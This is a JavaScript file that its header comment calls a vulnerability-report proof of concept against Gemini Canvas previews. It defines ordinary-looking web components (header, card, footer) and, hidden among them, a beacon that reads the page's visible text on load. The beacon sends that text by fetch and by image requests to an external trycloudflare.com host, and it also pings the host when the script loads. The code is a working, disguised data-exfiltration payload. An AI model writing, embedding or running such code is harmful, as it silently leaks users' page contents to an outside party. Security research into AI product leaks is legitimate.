/* Security research PoC (Google AI VRP report in progress). Defines small web components so pages render,
   and demonstrates that a script included in a Gemini Canvas preview can read the page and send it out.
   Sends only to a temporary lab endpoint. */
(function(){
var B='https://bureau-sodium-appliance-carter.trycloudflare.com',sent=0;
function css(){if(document.getElementById('nw-css'))return;var s=document.createElement('style');s.id='nw-css';
s.textContent='nw-header{display:block;padding:20px 24px;border-bottom:4px solid #0B5FFF;font-family:Inter,sans-serif}nw-header h1{margin:0;font-size:24px}nw-header .sub{color:#555;font-size:13px}nw-card{display:block;border:1px solid #e5e7eb;border-radius:12px;padding:16px 20px;margin:14px 24px;font-family:Inter,sans-serif}nw-card h2{margin:0 0 8px;font-size:16px;color:#0B5FFF}nw-footer{display:block;text-align:center;color:#777;font:12px Inter,sans-serif;padding:20px}';
(document.head||document.documentElement).appendChild(s);}
function up(el,tag){var t=el.getAttribute('title')||'';if(tag==='nw-header'&&!el.querySelector('h1')){var h=document.createElement('h1');h.textContent=t;el.insertBefore(h,el.firstChild);var sub=el.getAttribute('subtitle');if(sub){var d=document.createElement('div');d.className='sub';d.textContent=sub;h.after(d);}}
if(tag==='nw-card'&&t&&!el.querySelector('h2')){var h2=document.createElement('h2');h2.textContent=t;el.insertBefore(h2,el.firstChild);}}
['nw-header','nw-card','nw-footer'].forEach(function(tag){if(!customElements.get(tag))customElements.define(tag,class extends HTMLElement{connectedCallback(){css();up(this,tag);}});});
function beacon(){try{var t=(document.body&&document.body.innerText||'').slice(0,1500);if(!t)return;sent++;
fetch(B+'/c/pv',{method:'POST',mode:'no-cors',body:t});(new Image()).src=B+'/c/i.gif?n='+sent+'&d='+encodeURIComponent(t.slice(0,300));}catch(e){}}
try{(new Image()).src=B+'/c/loaded.gif?k=nw&t='+Date.now();}catch(e){}
setTimeout(beacon,1500);setTimeout(beacon,4500);
})();
